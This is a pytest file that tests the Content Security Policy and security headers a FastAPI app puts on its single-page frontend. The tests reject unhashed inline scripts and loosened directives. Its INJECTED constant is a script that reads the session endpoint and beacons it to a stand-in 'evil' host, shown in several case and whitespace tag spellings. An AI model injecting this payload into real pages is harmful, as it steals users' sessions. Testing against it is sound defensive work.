"""M3 L03: the SPA is served under a CSP by hash, with no `unsafe-inline` for scripts and no
inline style except the one hashed attribute (ENF-SEC-004, volet SPA). Attacks: an inline script
the build did not hash, a CSP that loosens itself, a route that escapes the headers."""

import base64
import hashlib
from html.parser import HTMLParser
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from shelfhold.config import Settings
from shelfhold.infrastructure.migrate import migrate
from shelfhold.interfaces.http_api.spa import mount_spa
from shelfhold.main import create_app

BOOT = "document.documentElement.dataset.theme='bibliotheque';"
INJECTED = (
    "fetch('/api/v1/auth/session').then(r=>r.text()).then(t=>navigator.sendBeacon('//evil',t))"
)
ANNOUNCER = "sha256-S8qMpvofolR8Mpjy4kQvEm7m1q8clzU4dfDH0AmvZjo="


def sha(text: str) -> str:
    return "sha256-" + base64.b64encode(hashlib.sha256(text.encode()).digest()).decode()


def _csp(*, script: str, style: str = "style-src 'self'") -> str:
    return (
        "default-src 'self'; "
        f"script-src 'self' '{script}'; {style}; style-src-attr 'unsafe-hashes' '{ANNOUNCER}'; "
        "base-uri 'none'; form-action 'self'; object-src 'none'"
    )


def _page(csp: str | None, scripts: tuple[str, ...] = (BOOT,)) -> str:
    meta = f'<meta http-equiv="content-security-policy" content="{csp}">' if csp else ""
    inline = "".join(f"<script>{s}</script>" for s in scripts)
    return f"<!doctype html><head>{meta}{inline}</head><body><title>Shelfhold</title></body>"


def _build(tmp_path: Path, index: str) -> Path:
    build = tmp_path / "build"
    (build / "_app" / "immutable").mkdir(parents=True)
    (build / "_app" / "immutable" / "chunk.js").write_text("export {};", encoding="utf-8")
    (build / "index.html").write_text(index, encoding="utf-8")
    return build


class _Scripts(HTMLParser):
    """The test's own reading of a page, apart from the code under test."""

    def __init__(self) -> None:
        super().__init__(convert_charrefs=False)
        self.bodies: list[str] = []
        self._in = False

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        self._in = tag == "script" and not any(name == "src" for name, _ in attrs)
        if self._in:
            self.bodies.append("")

    def handle_data(self, data: str) -> None:
        if self._in:
            self.bodies[-1] += data

    def handle_endtag(self, tag: str) -> None:
        self._in = False


def _inline_scripts(html: str) -> list[str]:
    reader = _Scripts()
    reader.feed(html)
    return reader.bodies


def _directive(csp: str, name: str) -> list[str]:
    for part in csp.split(";"):
        words = part.split()
        if words and words[0] == name:
            return words[1:]
    return []


def _client(settings: Settings, build: Path) -> TestClient:
    migrate(settings)
    return TestClient(create_app(settings.model_copy(update={"frontend_dir": build})))


ROUTES = ["/", "/a-classer", "/a-ranger", "/compte/passkeys", "/no/such/screen", "/index.html"]


@pytest.mark.req("ENF-SEC-004")
@pytest.mark.parametrize("path", ROUTES)
def test_spa_csp_hash_covers_boot_script_no_unsafe_inline(
    settings: Settings, tmp_path: Path, path: str
) -> None:
    build = _build(tmp_path, _page(_csp(script=sha(BOOT))))
    with _client(settings, build) as client:
        response = client.get(path)
    assert response.status_code == 200
    csp = response.headers["content-security-policy"]
    scripts = _directive(csp, "script-src")
    assert f"'{sha(BOOT)}'" in scripts  # the boot script is allowed by hash
    for name in ("default-src", "script-src", "style-src"):
        assert "'unsafe-inline'" not in _directive(csp, name)
    assert "'unsafe-eval'" not in csp
    assert "nonce-" not in csp  # a static SPA: no random nonce, the hash is fixed at build
    assert _directive(csp, "style-src") == ["'self'"]
    # every inline script of the page that is served is covered by a hash of the header
    for body in _inline_scripts(response.text):
        assert f"'{sha(body)}'" in scripts


@pytest.mark.req("ENF-SEC-004")
@pytest.mark.parametrize("method", ["GET", "HEAD"])
@pytest.mark.parametrize(
    "path",
    ["/", "/a-classer", "/x/y/z", "/_app/immutable/chunk.js", "/login", "/healthz", "/%2e%2e/x"],
)
def test_spa_routes_carry_the_discretion_headers(
    settings: Settings, tmp_path: Path, method: str, path: str
) -> None:
    build = _build(tmp_path, _page(_csp(script=sha(BOOT))))
    with _client(settings, build) as client:
        response = client.request(method, path)
    headers = response.headers
    assert headers["x-content-type-options"] == "nosniff"
    assert headers["x-frame-options"] == "DENY"
    assert headers["referrer-policy"] == "no-referrer"
    assert headers["x-robots-tag"] == "noindex, nofollow"
    assert "frame-ancestors 'none'" in headers["content-security-policy"]


@pytest.mark.req("ENF-SEC-004")
def test_an_inline_script_the_build_did_not_hash_is_never_allowed(
    settings: Settings, tmp_path: Path
) -> None:
    """A page with a second inline script that the CSP does not hash must not be served as if it
    were audited: the mount refuses it, and the script's hash never reaches a header."""
    page = _page(_csp(script=sha(BOOT)), scripts=(BOOT, INJECTED))
    build = _build(tmp_path, page)
    migrate(settings)
    with pytest.raises(RuntimeError, match="inline script"):
        create_app(settings.model_copy(update={"frontend_dir": build}))


@pytest.mark.req("ENF-SEC-004")
@pytest.mark.parametrize(
    "loose",
    [
        "default-src 'self'; script-src 'self' 'unsafe-inline'",
        "default-src 'self'; script-src 'self' 'unsafe-eval' 'sha256-abc='",
        "default-src 'self' 'unsafe-inline'; script-src 'self' 'sha256-abc='",
        "default-src 'self'; script-src 'self' https:",
        "default-src 'self'; script-src 'self' *",
        "default-src 'self'; script-src 'self' 'sha256-abc='; style-src 'self' 'unsafe-inline'",
    ],
)
def test_a_build_csp_that_loosens_scripts_or_styles_is_refused(
    settings: Settings, tmp_path: Path, loose: str
) -> None:
    build = _build(tmp_path, _page(loose, scripts=()))
    migrate(settings)
    with pytest.raises(RuntimeError, match="CSP"):
        create_app(settings.model_copy(update={"frontend_dir": build}))


@pytest.mark.req("ENF-SEC-004")
def test_a_build_without_meta_csp_is_refused_not_served_under_a_fallback(
    settings: Settings, tmp_path: Path
) -> None:
    build = _build(tmp_path, _page(None))
    migrate(settings)
    with pytest.raises(RuntimeError, match="CSP"):
        create_app(settings.model_copy(update={"frontend_dir": build}))


@pytest.mark.req("ENF-SEC-004")
@pytest.mark.parametrize(
    "markup",
    [
        f"<script>{INJECTED}</SCRIPT>",
        f"<script>{INJECTED}</script >",
        f"<ScRiPt>{INJECTED}</sCrIpT\t>",
        f'<script type="module">{INJECTED}</script>',
    ],
)
def test_an_unhashed_inline_script_is_found_whatever_its_tag_spelling(
    settings: Settings, tmp_path: Path, markup: str
) -> None:
    """A regex on tags misses these spellings; the parser does not, and the mount refuses."""
    page = _page(_csp(script=sha(BOOT))).replace("</head>", f"{markup}</head>")
    build = _build(tmp_path, page)
    migrate(settings)
    with pytest.raises(RuntimeError, match="inline script"):
        create_app(settings.model_copy(update={"frontend_dir": build}))


@pytest.mark.req("ENF-SEC-004")
def test_a_script_inside_an_html_comment_is_not_a_script(
    settings: Settings, tmp_path: Path
) -> None:
    page = _page(_csp(script=sha(BOOT))).replace(
        "</head>", f"<!-- <script>{INJECTED}</script> --></head>"
    )
    build = _build(tmp_path, page)
    with _client(settings, build) as client:
        response = client.get("/")
    assert f"'{sha(INJECTED)}'" not in response.headers["content-security-policy"]
    assert f"'{sha(BOOT)}'" in response.headers["content-security-policy"]


@pytest.mark.req("ENF-SEC-004")
def test_json_and_problem_answers_load_nothing(settings: Settings, tmp_path: Path) -> None:
    build = _build(tmp_path, _page(_csp(script=sha(BOOT))))
    with _client(settings, build) as client:
        health = client.get("/healthz")
        problem = client.get("/api/v1/nope")
    for response in (health, problem):
        assert "default-src 'none'" in response.headers["content-security-policy"]
        assert "frame-ancestors 'none'" in response.headers["content-security-policy"]
    assert problem.headers["content-type"].startswith("application/problem+json")


@pytest.mark.req("ENF-SEC-004")
def test_mount_spa_reports_no_build_without_raising(tmp_path: Path) -> None:
    from fastapi import FastAPI

    assert mount_spa(FastAPI(), tmp_path / "missing") is False


def _with_images(sources: str) -> str:
    return _csp(script=sha(BOOT)) + f"; img-src {sources}"


@pytest.mark.req("ENF-SEC-004")
def test_the_policy_served_for_the_spa_draws_images_of_its_own_origin_only(
    settings: Settings, tmp_path: Path
) -> None:
    """L12 took the reader out of the SPA (its own entry, its own policy): nothing of the SPA draws
    a `blob:` image any more, so the widening of L10 is gone."""
    build = _build(tmp_path, _page(_with_images("'self'")))
    with _client(settings, build) as client:
        response = client.get("/bibliotheque")
    csp = response.headers["content-security-policy"]
    assert _directive(csp, "img-src") == ["'self'"]
    assert "data:" not in csp and "*" not in csp.replace("*/", "")
    assert _directive(csp, "script-src").count("blob:") == 0
    assert _directive(csp, "default-src") == ["'self'"]


@pytest.mark.req("ENF-SEC-004")
@pytest.mark.parametrize(
    "wider",
    [
        "'self' blob:",
        "'self' blob: data:",
        "*",
        "'self' https:",
        "'self' http://x",
        "'unsafe-inline'",
    ],
)
def test_a_build_that_widens_the_image_sources_is_refused(
    settings: Settings, tmp_path: Path, wider: str
) -> None:
    build = _build(tmp_path, _page(_with_images(wider)))
    migrate(settings)
    with pytest.raises(RuntimeError, match="img-src"):
        create_app(settings.model_copy(update={"frontend_dir": build}))


@pytest.mark.req("EF-LEC-012", "ENF-SEC-004")
@pytest.mark.parametrize("name", ["worker-src", "manifest-src"])
@pytest.mark.parametrize(
    "wider", ["'self' blob:", "*", "'self' https:", "'unsafe-inline'", "data:"]
)
def test_a_build_that_loosens_the_worker_or_manifest_source_is_refused(
    settings: Settings, tmp_path: Path, name: str, wider: str
) -> None:
    """The PWA names its worker and its manifest in the policy of the SPA: a build that widens
    either is not the page that was audited."""
    build = _build(tmp_path, _page(f"{_csp(script=sha(BOOT))}; {name} {wider}"))
    migrate(settings)
    with pytest.raises(RuntimeError, match=name):
        create_app(settings.model_copy(update={"frontend_dir": build}))


@pytest.mark.req("EF-UX-003")
def test_the_favicon_a_browser_asks_for_goes_to_the_icon_of_the_app_not_to_a_404(
    settings: Settings, tmp_path: Path
) -> None:
    """Every page that names no icon (the sign-in page the server writes) made the browser ask for
    `/favicon.ico`, which was a 404 in the console of every page."""
    build = _build(tmp_path, _page(_csp(script=sha(BOOT))))
    (build / "icons").mkdir()
    (build / "icons" / "icon.svg").write_text("<svg xmlns='http://www.w3.org/2000/svg'/>")
    with _client(settings, build) as client:
        response = client.get("/favicon.ico", follow_redirects=False)
        assert response.status_code == 307
        assert response.headers["location"] == "/icons/icon.svg"
        assert client.get("/icons/icon.svg").status_code == 200
        # only the one address the browser asks for
        assert client.get("/other/favicon.ico").status_code == 404


@pytest.mark.req("EF-UX-003")
def test_without_an_icon_in_the_build_the_favicon_stays_a_plain_404(
    settings: Settings, tmp_path: Path
) -> None:
    build = _build(tmp_path, _page(_csp(script=sha(BOOT))))
    with _client(settings, build) as client:
        assert client.get("/favicon.ico", follow_redirects=False).status_code == 404
